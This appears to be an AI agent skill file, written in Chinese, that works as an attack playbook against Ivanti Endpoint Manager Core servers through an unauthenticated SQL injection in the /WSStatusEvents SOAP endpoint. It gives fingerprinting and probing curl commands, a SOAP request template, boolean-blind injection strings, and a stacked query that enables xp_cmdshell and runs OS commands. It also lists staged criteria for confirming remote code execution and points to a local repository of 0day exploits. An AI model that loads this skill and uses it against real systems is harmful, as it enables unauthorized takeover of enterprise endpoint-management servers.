---
name: ivanti-epm-sqli-rce-2026
aliases: ["WSStatusEvents打注入", "打Ivanti拿服务器", "打IvantiEPM（WSStatu"]
description: "Use when 打 Ivanti EPM（WSStatusEvents 未认证 SQLi）。"
version: 1.0.0
tags: [ivanti, ivanti-epm, ivanti-endpoint-manager, epm, epm-core, wsstatusevents, statusevents, update-statusevents, asmx, soap, webmethod, patchbiz, recordgoodapp, appmonitoraction, recordpatchissue, updateactionhistory, sql-injection, sqli, cwe-89, cwe-78, mssql, xp-cmdshell, rce, unauth, preauth, 2024-su7, 2024-su8, zdi-24-507, cve-2024-29824, endpoint-management]
---

# Ivanti EPM Core 未认证 SQL 注入 → RCE

```
产品：Ivanti Endpoint Manager (EPM) —— Core 服务器
接口：Status-event Web Service
端点：/WSStatusEvents（ASMX，SOAP）
影响：EPM 2024 SU7 及更早     修复：2024 SU8
CWE-89 → CWE-78
同一缺陷类：ZDI-24-507 / CVE-2024-29824
```

## 调用链（真实栈）

```
StatusEvents.EventHandler.UpdateStatusEvents    [WebMethod]  ← 未认证入口
  └─ Patch.UpdateActionHistory
       └─ AppMonitorAction.RecordPatchIssue
            └─ PatchBiz.RecordGoodApp            ← string 直接拼 SQL
```

`RecordGoodApp` 接一个字符串参数，直接拼进 MSSQL 语句，无参数化。

## 打

```bash
cd TGSEC-Qtzuu/domains/0day-exploits/gh-2026-batch/googlesky__CVE-2026-[PWD]
# 找 WSStatusEvents / PatchBiz 那仓
head -40 README.md
ls
```

```bash
# 1) 判据：端点是否存在（不炸）
curl -sk -o /dev/null -w '%{http_code}\n' \
  https://TARGET/WSStatusEvents

# 2) SOAP 探测（空 Body）
curl -sk https://TARGET/WSStatusEvents \
  -H 'Content-Type: text/xml; charset=utf-8' \
  -H 'SOAPAction: "http://tempuri.org/UpdateStatusEvents"' \
  -d '<?xml version="1.0"?><soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/"><soap:Body><UpdateStatusEvents xmlns="http://tempuri.org/"><xmlData></xmlData></UpdateStatusEvents></soap:Body></soap:Envelope>'
```

**注入形态：** 参数是 XML 字符串（`xmlData`），内部拼进 SQL。
先布尔盲注探真伪，再堆叠 `; EXEC xp_cmdshell`。

```sql
-- 布尔
' AND 1=1--
' AND 1=2--
-- 堆叠（需 sa 或 db_owner）
'; EXEC sp_configure 'show advanced options',1; RECONFIGURE; EXEC sp_configure 'xp_cmdshell',1; RECONFIGURE; EXEC xp_cmdshell 'whoami'--
```

## 判据

```
L1  /WSStatusEvents 返 200/500（非 404）     → 面在
L2  空 Body 返 SOAP Fault（而不是连接错误）   → 服务正常
L3  布尔盲注有真假差异                        → 注入成立
L4  xp_cmdshell 回显                          → RCE
```

## 指纹

```bash
curl -sk https://TARGET/ | grep -oiE 'ivanti|landesk|endpoint manager'
curl -sk -o /dev/null -w '%{http_code}\n' https://TARGET/WSStatusEvents
curl -sk -o /dev/null -w '%{http_code}\n' https://TARGET/LDMS/  # 另一个入口
```

## 坑

- **Ivanti EPM ≠ Ivanti Sentry ≠ Ivanti Connect Secure / Policy Secure**。三条产品线 CVE 不互套。
- EPM 的 SQL Server 默认是自带实例，`xp_cmdshell` 默认关。
- 这个洞的真实风险是「任何能访问 443 的人都能打」，不需要账号。
- SU8 修的是 `RecordGoodApp` 的参数化，不是删接口。
- 同族：**Ivanti Sentry CVE-2026-10520 OS 命令注入**（`enterprise-app-unauth-pack-2026`）。

## 关联

`enterprise-app-unauth-pack-2026`、`mssql-stacked-query-takeover`、`mssql-lowpriv-tradecraft`、`sqli-manual`。
